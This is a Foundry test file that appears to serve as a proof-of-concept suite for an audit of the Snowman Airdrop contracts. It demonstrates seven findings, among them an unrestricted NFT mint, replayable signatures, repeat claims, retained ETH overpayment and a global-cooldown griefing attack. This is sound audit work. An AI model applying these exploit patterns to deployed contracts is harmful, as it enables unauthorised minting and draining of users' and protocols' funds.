// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {Test} from "forge-std/Test.sol";
import {stdJson} from "forge-std/StdJson.sol";
import {Snow} from "../src/Snow.sol";
import {Snowman} from "../src/Snowman.sol";
import {SnowmanAirdrop} from "../src/SnowmanAirdrop.sol";
import {MockWETH} from "../src/mock/MockWETH.sol";

/// @notice Proof-of-concept suite for the Snowman Airdrop audit.
/// Each test isolates one validated finding (Critical -> Low).
/// Run with: forge test --match-contract PoCSnowman -vvv
contract PoCSnowman is Test {
    using stdJson for string;

    Snow snow;
    Snowman snowman;
    SnowmanAirdrop airdrop;
    MockWETH weth;
    address collector;

    address alice;
    uint256 aliceKey;
    address bob;
    uint256 bobKey;
    address attacker;
    address satoshi;

    bytes32 root;
    bytes32[] proofAlice;
    bytes32[] proofBob;

    string constant OUTPUT = "/script/flakes/output.json";

    function setUp() public {
        weth = new MockWETH();
        collector = makeAddr("collector");
        snow = new Snow(address(weth), 5, collector);
        snowman = new Snowman("data:image/svg+xml;base64,xxx");

        string memory output = vm.readFile(string.concat(vm.projectRoot(), OUTPUT));
        root = output.readBytes32("[0].root");
        proofAlice = output.readBytes32Array("[0].proof");
        proofBob = output.readBytes32Array("[1].proof");

        airdrop = new SnowmanAirdrop(root, address(snow), address(snowman));

        (alice, aliceKey) = makeAddrAndKey("alice"); // == leaf at index 0
        (bob, bobKey) = makeAddrAndKey("bob"); // == leaf at index 1
        attacker = makeAddr("attacker");
        satoshi = makeAddr("satoshi");
    }

    /// @dev Give `who` exactly 1 Snow (the only amount present in the merkle tree).
    /// NOTE: harness fix vs published PoC - use startPrank so the s_buyFee()
    /// staticcall in the {value:...} argument does not consume the prank.
    function _mintOneSnow(address who) internal {
        vm.deal(who, 1000 ether);
        vm.startPrank(who);
        snow.buySnow{value: snow.s_buyFee()}(1);
        vm.stopPrank();
    }

    function _approveAirdrop(address who) internal {
        vm.prank(who);
        snow.approve(address(airdrop), type(uint256).max);
    }

    function _sign(address who, uint256 key) internal returns (uint8 v, bytes32 r, bytes32 s) {
        bytes32 digest = airdrop.getMessageHash(who);
        (v, r, s) = vm.sign(key, digest);
    }

    // =========================================================================
    // FINDING #1 (Critical): Snowman.mintSnowman has NO access control
    // Any account can mint unlimited Snowman NFTs for free.
    // =========================================================================
    function test_critical_openMint() public {
        vm.prank(attacker);
        snowman.mintSnowman(attacker, 100);
        assertEq(snowman.balanceOf(attacker), 100);
    }

    // =========================================================================
    // FINDING #2 (High): claimSnowman never enforces a one-time claim.
    // s_hasClaimedSnowman is written but never checked -> re-claimable.
    // =========================================================================
    function test_high_noClaimOnceGuard() public {
        _mintOneSnow(alice);
        _approveAirdrop(alice);
        (uint8 v, bytes32 r, bytes32 s) = _sign(alice, aliceKey);
        vm.prank(satoshi);
        airdrop.claimSnowman(alice, proofAlice, v, r, s);
        assertEq(snowman.balanceOf(alice), 1);

        // Re-acquire exactly 1 Snow and claim AGAIN (no once-guard blocks it).
        _mintOneSnow(alice);
        _approveAirdrop(alice);
        (v, r, s) = _sign(alice, aliceKey);
        vm.prank(satoshi);
        airdrop.claimSnowman(alice, proofAlice, v, r, s);
        assertEq(snowman.balanceOf(alice), 2); // impossible if one-time enforced
    }

    // =========================================================================
    // FINDING #3 (High): EIP-712 signature is replayable (no nonce/deadline).
    // Replaying the SAME signature after re-acquiring Snow still verifies.
    // =========================================================================
    function test_high_replayableSignature() public {
        _mintOneSnow(alice);
        _approveAirdrop(alice);
        (uint8 v, bytes32 r, bytes32 s) = _sign(alice, aliceKey);
        vm.prank(satoshi);
        airdrop.claimSnowman(alice, proofAlice, v, r, s); // first claim
        assertEq(snowman.balanceOf(alice), 1);

        // Replay the ORIGINAL signature verbatim after re-acquiring Snow.
        _mintOneSnow(alice);
        _approveAirdrop(alice);
        vm.prank(satoshi);
        airdrop.claimSnowman(alice, proofAlice, v, r, s); // replay -> succeeds
        assertEq(snowman.balanceOf(alice), 2);
    }

    // =========================================================================
    // FINDING #4 (Medium): buySnow double-charges / silently loses sent ETH.
    // If msg.value != exact fee, the WETH branch still runs AND the ETH is kept.
    // =========================================================================
    function test_medium_buySnowDoubleCharge() public {
        weth.mint(attacker, 1000e18);
        vm.prank(attacker);
        weth.approve(address(snow), 1000e18);

        uint256 ethBefore = address(snow).balance;
        uint256 wethBefore = weth.balanceOf(attacker);
        uint256 overpay = 10e18; // intentionally != exact fee (5e18)

        vm.deal(attacker, 100 ether); // harness fix: fund the value sender
        vm.prank(attacker);
        snow.buySnow{value: overpay}(1);

        // Overpaid ETH is retained (never refunded); WETH fee still pulled.
        assertEq(address(snow).balance, ethBefore + overpay);
        assertEq(weth.balanceOf(attacker), wethBefore - snow.s_buyFee());
        assertEq(snow.balanceOf(attacker), 1);
    }

    // =========================================================================
    // FINDING #5 (Medium): s_earnTimer is GLOBAL, not per-user -> earn DoS.
    // Only one free Snow per week across the whole protocol; buySnow resets it.
    // =========================================================================
    function test_medium_globalEarnCooldown() public {
        vm.prank(alice);
        snow.earnSnow(); // ok, sets the single global timer
        vm.expectRevert(Snow.S__Timer.selector);
        vm.prank(bob);
        snow.earnSnow(); // blocked for EVERYONE for 1 week

        // buySnow writes the same global timer -> griefers can keep blocking earn.
        vm.deal(attacker, 100 ether); // harness fix: fund the value sender
        vm.startPrank(attacker);
        snow.buySnow{value: snow.s_buyFee()}(1);
        vm.stopPrank();
        vm.expectRevert(Snow.S__Timer.selector);
        vm.prank(alice);
        snow.earnSnow(); // still blocked even though alice did not earn recently
    }

    // =========================================================================
    // FINDING #6 (Medium): "burned" Snow is permanently locked in the airdrop.
    // collectFee() only sweeps WETH/ETH, never the Snow ERC20.
    // =========================================================================
    function test_medium_lockedSnow() public {
        _mintOneSnow(alice);
        _approveAirdrop(alice);
        (uint8 v, bytes32 r, bytes32 s) = _sign(alice, aliceKey);
        vm.prank(satoshi);
        airdrop.claimSnowman(alice, proofAlice, v, r, s);

        uint256 stuck = snow.balanceOf(address(airdrop));
        assertGt(stuck, 0);
        // Collector fee sweep does NOT recover the locked Snow.
        vm.prank(collector);
        snow.collectFee();
        assertEq(snow.balanceOf(address(airdrop)), stuck);
    }

    // =========================================================================
    // FINDING #7 (Low): MESSAGE_TYPEHASH typo ("addres") breaks external signers.
    // A signature built with the CORRECT typehash fails verification.
    // =========================================================================
    function test_low_typehashTypo() public {
        _mintOneSnow(alice);
        _approveAirdrop(alice);

        // Digest an external integrator would compute (correct typehash).
        bytes32 domainSep = keccak256(
            abi.encode(
                keccak256("EIP712Domain(string name,string version,uint256 chainId,address verifyingContract)"),
                keccak256(bytes("Snowman Airdrop")),
                keccak256(bytes("1")),
                block.chainid,
                address(airdrop)
            )
        );
        bytes32 correctTH = keccak256("SnowmanClaim(address receiver, uint256 amount)");
        bytes32 structHash = keccak256(abi.encode(correctTH, alice, uint256(1)));
        bytes32 correctDigest = keccak256(abi.encodePacked(uint16(0x1901), domainSep, structHash));

        (uint8 v, bytes32 r, bytes32 s) = vm.sign(aliceKey, correctDigest);
        vm.expectRevert(SnowmanAirdrop.SA__InvalidSignature.selector);
        vm.prank(satoshi);
        airdrop.claimSnowman(alice, proofAlice, v, r, s);
    }
}
